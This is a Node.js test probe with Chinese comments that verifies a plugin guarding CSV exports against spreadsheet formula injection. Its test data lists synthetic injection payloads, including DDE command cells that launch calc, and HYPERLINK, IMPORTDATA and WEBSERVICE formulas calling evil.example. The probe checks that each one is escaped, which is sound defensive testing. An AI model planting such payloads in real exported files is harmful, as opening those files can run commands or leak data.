#!/usr/bin/env node
/**
 * probe-b7-05-export-guard — 批7-05（issue #23）CSV 导出守卫 tabularExportGuard
 * 插件化整合验收探针。
 *
 * 执行口径（业主 2026-11-21 器官移植禁令更正评论，晚于票面原文；#22 flow 包
 * 先例同款）：能力经 DSH 宿主挂载承接——legal 包 @juscite/dsh-legal 驻留
 * plugins/dsh-engine/legal/（宿主半 index.js/package.json/cordis.patch.yml/
 * README 本仓新写，形态样板=池内既有四包），经 DSH 宿主按 plugins.json 装配
 * （5 插件池：workspace+skills+docs+flow+legal，runtime/src 零改动）。
 *   票面来源更正记账：票文/派单称「engine juscite-legal 包」——engine fork
 *   检出 packages/ 实证无 juscite-legal 包，juscite-legal 实在 zcode 冻结仓
 *   （salvage-zcode.md 漏项 #14 同证）。zcode 冻结资产=铁律 2 明列「非插件
 *   形态资产」→ 走移植路线装进既有插件池（零新造注册面/装载器/审批路径/
 *   插件格式——plugins.json 行+defineTool 全部既有机制）。
 *   能力核心 legal/tabular-export-guard.mjs = zcode
 *   packages/juscite-legal/src/kernel/tabularExportGuard.ts @ f532448 的
 *   TS→ESM 转写（仅剥离类型标注，逻辑/注释逐行同源；源件 .ts 宿主 node22
 *   不能 import——非逐字节情形，PROVENANCE.md 记账；行为等值性=施工期
 *   node26 strip-types 对源件/转写件 42 案例对表全同）。
 *   同包冗余面不挂载即治理：kernel 其余 18 件+src/panels 渲染面+test 不进池。
 *   票面对照数字更正记账：票文称 s01「48 断言」——zcode 冻结 s01 实测
 *   16 check（MUST_BLOCK 10 + MUST_KEEP 6）；本票另加源仓 vitest 合同测试
 *   20 负例 payload 对表，合计 36 注入/豁免场景零穿透（数字以下方实跑为准）。
 *
 * 验收画像（票面 DoD「对抗 s01 场景过验（公式注入零穿透）+ #15 交付探针
 * 联动」+ 落点列挂载面探针；s01 场景清单 = zcode
 * tests/adversarial/s01-csv-formula-injection.mjs 逐条对表，vitest 负例 =
 * zcode packages/juscite-legal/test/tabularExportGuard.test.ts CSV_PAYLOADS；
 * 【批7-08 #26 联动重定目标 2026-11-21】池 manifest 增 schedule-links 包 →
 * 本探针 M 段池态断言 5→6 包 / 34→40 工具 / 审计 34→40、35→44 路由
 * （schedule-links 9 条 HTTP 面=G2 柜台）；G/D 两段能力断言零改动；
 * schedule-links 逐能力验收=probe-b7-08-schedule-links.mjs（批7-08 新增）。
 * 【批7-09 #27 联动重定目标 2026-11-21】池 manifest 增 cases 包（@juscite/dsh-cases
 * 作用域挂载面，issue #27 案件风险体检插件化整合）→ 本探针 M 段池态断言
 * 6→7 包 / 40→41 工具 / 审计 40→41、44→45 路由（cases 1 条 HTTP 面=G2 柜台）；
 * G/D 两段能力断言零改动；cases 逐能力验收=probe-b7-09-case-risk.mjs
 * （批7-09 新增））：
 *   M 挂载段：真宿主 mountFromManifest 全链——started=7 / failed=0 /
 *      skipped=0；legal 模块 juscite.bridge.juscite-legal 1 工具
 *      csv_export_guard 落 ToolDecl + EXACT-NAME 出线（全池 41=9+7+15+2+1+6+1）
 *      + 策略面；G2 柜台 44 条 fetch 路由（legal 零 HTTP 面）+ 柜台审计
 *      tools 40 / connection 44 笔。
 *   G 守卫段（s01 全场景 + vitest 负例逐条对表，一律经挂载工具面 toolRun
 *      驱动）：MUST_BLOCK 10 场景零穿透（lead=true 且 guarded="'" + 原值）；
 *      MUST_KEEP 6 场景原样放行（guarded 与原值全同）；vitest 20 负例全拦；
 *      金额豁免 lead 语义（+300/-1200.00 lead=true 但 passthrough=豁免出口；
 *      7200.00/普通文本 lead=false）；批量 1:1 零丢弃 + ref 随行 + 空数组
 *      total=0 + 非字符串按 String() 口径；模块面 import 直测（转写件三导出
 *      在位+单条行为）。
 *   D 退役段：disposeAll 逆序退役 → 5 模块摘除 / 柜台路由表清空 / staging
 *      清理。
 *
 * #15 交付探针联动零回归 = probe-b6-g6-rich-copy.mjs 复跑（本票不内嵌复制其
 * 断言——量测对象同一 HEAD，数字随票面回报；#22 联动 probe-b5a 先例同款）。
 * 落点列（#15 导出面内嵌守卫件）插件化口径转译：守卫能力本票挂载落位+验收，
 * 导出面消费接线（renderer 经工具通道调用）属后续票。
 *
 * 口径：进程内（真实 dist DshPluginHost/ModuleHost/Store/EventBus/ApprovalGate，
 * 零端口零配额）；测试一律合成材料（s01/探针全部合成 payload，零真实案件
 * 数据）；DSH_HOME/JUSCITE_* 八键全部重定向临时目录（先设 env 后挂载；真实
 * ~/.dsh 零接触）。legal 包纯函数零 env 读取。
 * 运行：node probes/probe-b7-05-export-guard.mjs（全绿 exit 0；破线 exit 1）。
 */
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { ensureAbiCompatibleNode, makeChecks } from './rig.mjs';

ensureAbiCompatibleNode();

const REPO = fileURLToPath(new URL('..', import.meta.url));
const DIST = join(REPO, 'runtime', 'dist');
const POOL = join(REPO, 'plugins', 'dsh-engine');
const POOL_MANIFEST = join(POOL, 'plugins.json');

if (!existsSync(join(DIST, 'host', 'dsh', 'host.js'))) {
  console.error('FAIL: runtime/dist/host/dsh/host.js not found; build first (npm run build in runtime/)');
  process.exit(1);
}
if (!existsSync(join(POOL, 'legal', 'index.js'))) {
  console.error(`FAIL: plugins/dsh-engine/legal/index.js not found at ${POOL}`);
  process.exit(1);
}
if (!existsSync(POOL_MANIFEST)) {
  console.error(`FAIL: plugins.json not found at ${POOL_MANIFEST}`);
  process.exit(1);
}

const { check, finish } = makeChecks();
const imp = (p) => import(pathToFileURL(join(DIST, p)).href);

const { openStore } = await imp('store/db.js');
const { EventBus } = await imp('server/events.js');
const { ApprovalGate } = await imp('server/approval-gate.js');
const { UserInputGate } = await imp('server/user-input-gate.js');
const { DshPluginHost } = await imp('host/dsh/host.js');

// ---------------------------------------------------------------------------
// env 重定向（workspace/skills/docs 三包在模块加载或 apply 期读 DSH_HOME 系——
// 先设 env 后挂载；finally 复原；真实 ~/.dsh 零接触；legal 包零 env 读取）
// ---------------------------------------------------------------------------

const ROOT = mkdtempSync(join(tmpdir(), 'juscite-b705-probe-'));
const DSH_HOME = join(ROOT, 'dsh-home');
// 日程待办域搬迁（2026-11-25）：schedule-links 包扩容 board 承接面按
// JUSCITE_DATA_DIR 定位存储（serve-entry 生产注入；进程内宿主探针同款种子通道
// probe-b7-01/113 先例）——不补种则挂载段因新面定位链无着落新增失败原因（本
// 探针池态计数系存量陈旧挂账，包内事实仍应可测）。
const ENV_KEYS = ['DSH_HOME', 'JUSCITE_DATA_DIR', 'JUSCITE_DOCS_DB', 'JUSCITE_CASES_DB', 'JUSCITE_REDACTION_DB', 'JUSCITE_RESEARCH_DIR', 'JUSCITE_SKILLS_DIR', 'JUSCITE_SKILL_MARKET', 'JUSCITE_SKILL_TRASH'];
const ENV_SAVED = new Map(ENV_KEYS.map((key) => [key, process.env[key]]));
for (const [key, value] of [
  ['DSH_HOME', DSH_HOME],
  ['JUSCITE_DATA_DIR', join(ROOT, 'runtime-data')],
  ['JUSCITE_DOCS_DB', join(ROOT, 'docs-data', 'docs.db')],
  ['JUSCITE_CASES_DB', join(ROOT, 'plugin-cases.db')],
  ['JUSCITE_REDACTION_DB', join(ROOT, 'plugin-redaction.db')],
  ['JUSCITE_RESEARCH_DIR', join(ROOT, 'plugin-research')],
  ['JUSCITE_SKILLS_DIR', join(DSH_HOME, 'skills')],
  ['JUSCITE_SKILL_MARKET', join(DSH_HOME, 'skill-market')],
  ['JUSCITE_SKILL_TRASH', join(DSH_HOME, 'skill-trash')],
]) process.env[key] = value;

const cleanups = [];
cleanups.push(() => {
  for (const [key, value] of ENV_SAVED) {
    if (value === undefined) delete process.env[key];
    else process.env[key] = value;
  }
  rmSync(ROOT, { recursive: true, force: true });
});
process.on('exit', () => { for (const fn of cleanups) { try { fn(); } catch { /* disposable */ } } });

// --- 插件案库夹具（workspace 包 apply 期读 JUSCITE_CASES_DB；合成案一行）---
{
  const { DatabaseSync } = await import('node:sqlite');
  const db = new DatabaseSync(join(ROOT, 'plugin-cases.db'));
  db.exec(`CREATE TABLE cases (
    id TEXT PRIMARY KEY,
    title TEXT NOT NULL,
    workspace_path TEXT,
    case_no TEXT,
    subtitle TEXT,
    party TEXT,
    amount TEXT,
    case_type TEXT,
    updated_at TEXT
  )`);
  db.prepare('INSERT INTO cases (id, title, workspace_path) VALUES (?, ?, ?)')
    .run('case_b705', '探针案（批7-05）', join(ROOT, 'plugin-workspace'));
  db.close();
}

// ---------------------------------------------------------------------------
// rig（进程内真宿主；approvalPolicy='auto'=serve-entry 缺省；每次工具执行配
// thread+running turn——I-3 orphaned-turn fail-closed 先验归属）
// ---------------------------------------------------------------------------

const dataDir = mkdtempSync(join(tmpdir(), 'juscite-b705-host-'));
cleanups.push(() => rmSync(dataDir, { recursive: true, force: true }));
const store = openStore(dataDir);
const bus = new EventBus(store);
const gate = new ApprovalGate(store, bus, { timeoutMs: 120_000 });
const userInputGate = new UserInputGate();
const externalNames = [];
const externalPolicies = [];
const host = new DshPluginHost({
  dataDir,
  store,
  bus,
  gate,
  userInputGate,
  approvalPolicy: 'auto',
  registerToolNames: (names) => externalNames.push(...names),
  registerToolPolicies: (policies) => { for (const [k, v] of policies) externalPolicies.push([k, v]); },
});

let turnSeq = 0;
const mkThread = () => {
  const id = `thread_b705_${++turnSeq}`;
  store.createThread({ id, title: id, status: 'idle', mode: 'agent' });
  store.createTurn({ id: `turn_${id}`, thread_id: id, status: 'running' });
  return { threadId: id, turnId: `turn_${id}`, mode: 'agent', callId: `c_${turnSeq}` };
};

const WS_MODULE = 'juscite.bridge.juscite-workspace';
const SK_MODULE = 'juscite.bridge.juscite-skills';
const DOCS_MODULE = 'juscite.bridge.juscite-docs';
const FLOW_MODULE = 'juscite.bridge.juscite-flow';
const LEGAL_MODULE = 'juscite.bridge.juscite-legal';
const SL_MODULE = 'juscite.bridge.juscite-schedule-links'; // 批7-08 #26 池增（本探针 M 段池态断言联动重定目标）
const LEGAL_TOOLS = ['csv_export_guard'];

const toolRun = async (module, name, args) => {
  const decl = host.moduleHost().toolsOf(module).find((t) => t.name === name);
  if (!decl) throw new Error(`tool ${name} not found on ${module}`);
  return decl.run(args, mkThread());
};

// =========================================================================
// M 挂载段：真宿主 mountFromManifest 全链（5 插件池）
// =========================================================================

console.log('[b7-05] M 挂载段');
{
  const report = await host.mountFromManifest(POOL_MANIFEST);
  check('M1/清单装配', 'plugins.json → started=7 / failed=0 / skipped=0（workspace+skills+docs+flow+legal+schedule-links+cases 挂载[schedule-links=批7-08 #26、cases=批7-09 #27 联动]；失败具名不静默）',
    report.started.length === 7 && report.failed.length === 0 && report.skipped.length === 0,
    JSON.stringify({ started: report.started.map((r) => r.module), failed: report.failed.map((r) => r.reason) }));
  check('M2/legal模块名', 'legal 模块 = juscite.bridge.juscite-legal 在 started（patch 行 id 推断）',
    report.started.some((r) => r.module === LEGAL_MODULE),
    report.started.map((r) => r.module).join(','));

  const legalTools = host.moduleHost().toolsOf(LEGAL_MODULE).map((t) => t.name);
  check('M3/legal一工具', 'legal 1 工具落 ToolDecl（csv_export_guard，恰一件）',
    legalTools.length === 1 && LEGAL_TOOLS.every((n) => legalTools.includes(n)), legalTools.sort().join(','));

  check('M4/出线面', '全池 41 工具名（9+7+15+2+1+6+1，legal 1=批7-05、schedule-links 6=批7-08、case_risk 1=批7-09 联动）经 registerToolNames EXACT-NAME 出线；csv_export_guard 在列',
    externalNames.length === 41 && LEGAL_TOOLS.every((n) => externalNames.includes(n)),
    externalNames.sort().join(','));
  check('M5/策略面', '策略随工具出线（缺省 on-request=写面过审批门的宿主口径；全池 41[批7-08 联动 34→40、批7-09 联动 40→41]）',
    externalPolicies.length === 41 && LEGAL_TOOLS.every((n) => externalPolicies.some(([k, p]) => k === n && p === 'on-request')),
    `total=${externalPolicies.length}`);

  const routes = host.connectionFetchRoutesList();
  const legalRoutes = routes.filter((r) => r.pluginId === LEGAL_MODULE).map((r) => r.path);
  check('M6/G2柜台路由', 'legal 零 HTTP 面（inject 仅 tools），无 /api/juscite-legal/* 路由 → 全池 45 条路由（9+8+18+0+0+9+1；schedule-links 9=批7-08 联动、cases 1=批7-09 联动）',
    routes.length === 45 && legalRoutes.length === 0,
    `legal=${legalRoutes.length} total=${routes.length}`);

  const audit = host.auditLogList();
  check('M7/柜台审计', '每键审计日志点留痕（#21；全池 tools.register 41 笔[批7-08 联动 34→40、批7-09 联动 40→41] + connection.fetch.register 45 笔[批7-08 联动 35→44、批7-09 联动 44→45]，四元组形态）',
    audit.filter((e) => e.key === 'tools' && e.op === 'register').length === 41
    && audit.filter((e) => e.key === 'connection' && e.op === 'fetch.register').length === 45
    && audit.every((e) => typeof e.pluginId === 'string' && typeof e.at === 'string' && (e.outcome === 'ok' || e.outcome === 'error')),
    `tools=${audit.filter((e) => e.key === 'tools').length} connection=${audit.filter((e) => e.key === 'connection').length}`);
}

// =========================================================================
// G 守卫段：s01 全场景 + vitest 20 负例逐条对表（经挂载工具面 toolRun 驱动）
// =========================================================================

console.log('[b7-05] G 守卫段（对抗 s01 + vitest 负例）');
{
  // --- 场景正本（逐字取自 zcode 冻结 s01-csv-formula-injection.mjs；全合成材料）---
  const S01_MUST_BLOCK = [
    { name: 'fullwidth-equals', value: '＝HYPERLINK("http://evil.example/x","点")' },
    { name: 'fullwidth-plus', value: '＋cmd|\'/C calc\'!A0' },
    { name: 'fullwidth-minus', value: '－2+3+cmd|\'/C notepad\'!A0' },
    { name: 'fullwidth-at', value: '＠SUM(A1:A2)' },
    { name: 'zwsp-equals', value: '\u200B=CMD|\'/C calc\'!A0' },
    { name: 'zwnj-fullwidth-plus', value: '\u200C＋cmd|\'/C calc\'!A0' },
    { name: 'zwsp-then-newline-fullwidth', value: '\u200B\n＝SUM(1+1)' },
    { name: 'double-prefix', value: '==\'=CMD|\'/C calc\'!A0' },
    { name: 'newline-injection', value: '备注\n=CMD|\'/C calc\'!A0' },
    { name: 'newline-crlf-at', value: 'ok\r\n＠SUM(1)' },
  ];
  const S01_MUST_KEEP = ['-1200.00', '+300', '-1,200.50', '7200.00', '普通备注，含逗号', '第一行\n第二行'];
  // --- 源仓 vitest 合同测试负例 20（逐字取自 tabularExportGuard.test.ts CSV_PAYLOADS）---
  const VITEST_PAYLOADS = [
    "=cmd|'/C calc'!A0",
    "=CMD|' /C calc'!A0",
    "=2+5+cmd|'/C calc'!A0",
    '=HYPERLINK("http://evil.example/x","点击")',
    '=HYPERLINK("javascript:alert(1)","x")',
    '+1-1',
    "+cmd|'/C calc'!A0",
    "-2+3+cmd|'/C notepad'!A0",
    '@SUM(A1:A2)',
    "@cmd|'/C calc'!A0",
    "\t=cmd|'/C calc'!A0",
    "\r=cmd|'/C calc'!A0",
    '\n=1+1',
    " =cmd|'/C calc'!A0",
    '\t+HYPERLINK("http://evil.example","x")',
    '\t-2+2',
    '\r@SUM(1,2)',
    '=IMPORTDATA("http://evil.example/csv.csv")',
    '=WEBSERVICE("http://evil.example/ping")',
    "=@SUM(1+1)*cmd|'/C calc'!A0",
  ];

  // G1: s01 MUST_BLOCK 10 场景批量——零穿透（lead=true 且 guarded="'" + 原值）
  const blocked = await toolRun(LEGAL_MODULE, 'csv_export_guard', {
    entries: S01_MUST_BLOCK.map((s) => ({ value: s.value, ref: s.name })),
  });
  check('G0/批量形状', '批量守卫形状：mode=deterministic + total=10 与输入一一对应 + counts 二键闭合且合计=total + note 在位',
    blocked?.mode === 'deterministic' && blocked?.total === 10
    && blocked?.counts && typeof blocked.counts.escaped === 'number' && typeof blocked.counts.kept === 'number'
    && (blocked.counts.escaped + blocked.counts.kept) === blocked.total
    && typeof blocked?.note === 'string',
    JSON.stringify(blocked?.counts));
  const blockBad = [];
  for (const [i, s] of S01_MUST_BLOCK.entries()) {
    const r = blocked?.results?.[i];
    const ok = r?.lead === true && r?.guarded === `'${s.value}` && r?.action === 'prefix_quote' && r?.ref === s.name && r?.value === s.value;
    if (!ok) blockBad.push(`${s.name}: ${JSON.stringify(r)}`);
  }
  check('G1/s01注入零穿透', `s01 MUST_BLOCK 10 场景逐条：lead=true + guarded="'"+原值 + action=prefix_quote + ref 随行（公式注入零穿透，票面 DoD）`,
    blockBad.length === 0, blockBad.join(' | ') || '10/10 零穿透');

  // G2: s01 MUST_KEEP 6 场景——原样放行（guarded 与原值全同=零改写）
  const kept = await toolRun(LEGAL_MODULE, 'csv_export_guard', {
    entries: S01_MUST_KEEP.map((v) => ({ value: v })),
  });
  const keepBad = [];
  for (const [i, v] of S01_MUST_KEEP.entries()) {
    const r = kept?.results?.[i];
    if (r?.guarded !== v || r?.action !== 'passthrough') keepBad.push(`${JSON.stringify(v)}: ${JSON.stringify(r)}`);
  }
  check('G2/s01放行零改写', 's01 MUST_KEEP 6 场景逐条：guarded 与原值全同 + action=passthrough（纯数字金额/普通文本/多行普通文本不拦不改写）',
    keepBad.length === 0 && kept?.total === 6, keepBad.join(' | ') || '6/6 零改写');

  // G3: 源仓 vitest 20 负例 payload——全拦
  const vit = await toolRun(LEGAL_MODULE, 'csv_export_guard', {
    entries: VITEST_PAYLOADS.map((v) => ({ value: v })),
  });
  const vitBad = [];
  for (const [i, v] of VITEST_PAYLOADS.entries()) {
    const r = vit?.results?.[i];
    if (r?.lead !== true || r?.guarded !== `'${v}`) vitBad.push(`${JSON.stringify(v)}: ${JSON.stringify(r)}`);
  }
  check('G3/vitest负例全拦', '源仓 vitest 合同测试 20 负例 payload 逐条：lead=true + 前置 \' 转义（=cmd/HYPERLINK/IMPORTDATA/WEBSERVICE/前导空白先行/换行先行全族）',
    vitBad.length === 0 && vit?.counts?.escaped === 20, vitBad.join(' | ') || '20/20 全拦');

  // G4: 金额豁免 lead 语义——lead=true 但 passthrough（豁免出口）；非符号值 lead=false
  const exempt = await toolRun(LEGAL_MODULE, 'csv_export_guard', {
    entries: [{ value: '+300', ref: 'amount-plus' }, { value: '-1200.00', ref: 'amount-neg' }, { value: '-1,200.50', ref: 'amount-thousands' }, { value: '7200.00', ref: 'amount-plain' }],
  });
  check('G4/金额豁免语义', '金额豁免四形：+300/-1200.00/-1,200.50 lead=true（起始符在首）但 action=passthrough=豁免出口；7200.00 lead=false；guarded 全与原值同',
    exempt?.results?.[0]?.lead === true && exempt?.results?.[0]?.action === 'passthrough'
    && exempt?.results?.[1]?.lead === true && exempt?.results?.[1]?.action === 'passthrough'
    && exempt?.results?.[2]?.lead === true && exempt?.results?.[2]?.action === 'passthrough'
    && exempt?.results?.[3]?.lead === false && exempt?.results?.[3]?.action === 'passthrough'
    && exempt?.results?.every((r) => r.guarded === r.value) === true,
    JSON.stringify(exempt?.results?.map((r) => [r.ref, r.lead, r.action])));

  // G5: 形状负向——ref 缺省不回带键 + 空数组 total=0 + 非字符串按 String() 口径（源件语义）
  const noRef = await toolRun(LEGAL_MODULE, 'csv_export_guard', { entries: [{ value: '=x' }] });
  const empty = await toolRun(LEGAL_MODULE, 'csv_export_guard', { entries: [] });
  const numish = await toolRun(LEGAL_MODULE, 'csv_export_guard', { entries: [{ value: 123 }] });
  check('G5/形状负向', 'ref 缺省不回带键 + 空数组 total=0 counts 双零 + 非字符串 value 按 String() 口径字符串化（123 → "123"，源件 String(value ?? "") 语义）',
    noRef?.results?.[0]?.value === '=x' && !('ref' in (noRef?.results?.[0] ?? {}))
    && empty?.total === 0 && empty?.counts?.escaped === 0 && empty?.counts?.kept === 0
    && numish?.results?.[0]?.value === '123' && numish?.results?.[0]?.guarded === '123',
    JSON.stringify([noRef?.results?.[0], empty?.total, numish?.results?.[0]]));

  // G6: 模块面 import 直测（staged 转写件：三导出在位 + 单条行为 + 闭集形状）
  const stagedRoot = join(dataDir, 'dsh-plugins', 'staged');
  let stagedLegalDir = '';
  for (const dir of existsSync(stagedRoot) ? readdirSync(stagedRoot) : []) {
    const pj = join(stagedRoot, dir, 'package.json');
    if (existsSync(pj) && JSON.parse(readFileSync(pj, 'utf8')).name === '@juscite/dsh-legal') {
      stagedLegalDir = join(stagedRoot, dir);
      break;
    }
  }
  if (stagedLegalDir === '') {
    check('G6/模块面', 'staged @juscite/dsh-legal 目录定位（挂载期 staging 拷贝）', false, 'not found');
  } else {
    const teg = await import(pathToFileURL(join(stagedLegalDir, 'tabular-export-guard.mjs')).href);
    check('G6/模块面导出', '转写件三导出在位：csvFormulaGuard / isCsvFormulaLead / CSV_FORMULA_LEAD_CHARS（六元闭集）+ 单条行为与工具面同判',
      typeof teg.csvFormulaGuard === 'function' && typeof teg.isCsvFormulaLead === 'function'
      && JSON.stringify([...teg.CSV_FORMULA_LEAD_CHARS].sort()) === JSON.stringify(['=', '+', '-', '@', '\t', '\r'].sort())
      && teg.isCsvFormulaLead('\u200B\n＝SUM(1+1)') === true
      && teg.csvFormulaGuard('+300') === '+300'
      && teg.csvFormulaGuard('=cmd') === "'=cmd",
      JSON.stringify([...teg.CSV_FORMULA_LEAD_CHARS]));
  }
}

// =========================================================================
// D 退役段：disposeAll 逆序退役
// =========================================================================

console.log('[b7-05] D 退役段');
{
  const order = host.disposeAll();
  check('D1/退役', 'disposeAll → 七模块逆序退役（legal/schedule-links/cases 在册；G2 柜台路由表清空）',
    order.includes(LEGAL_MODULE) && order.includes(SL_MODULE) && order.includes(FLOW_MODULE) && order.includes(DOCS_MODULE) && order.includes(WS_MODULE) && order.includes(SK_MODULE)
    && order.includes('juscite.bridge.juscite-cases')
    && host.connectionFetchRoutesList().length === 0,
    JSON.stringify(order));
  check('D2/工具摘除', '退役后 ToolDecl 摘除（legal toolsOf 空）',
    host.moduleHost().toolsOf(LEGAL_MODULE).length === 0, 'toolsOf empty');
  const stagedRoot = join(dataDir, 'dsh-plugins', 'staged');
  const stagedLeft = existsSync(stagedRoot) ? readdirSync(stagedRoot) : [];
  check('D3/staging清理', 'staging 目录清理（<dataDir>/dsh-plugins/staged 空）',
    stagedLeft.length === 0, JSON.stringify(stagedLeft));
}

process.exit(finish('probe-b7-05-export-guard'));
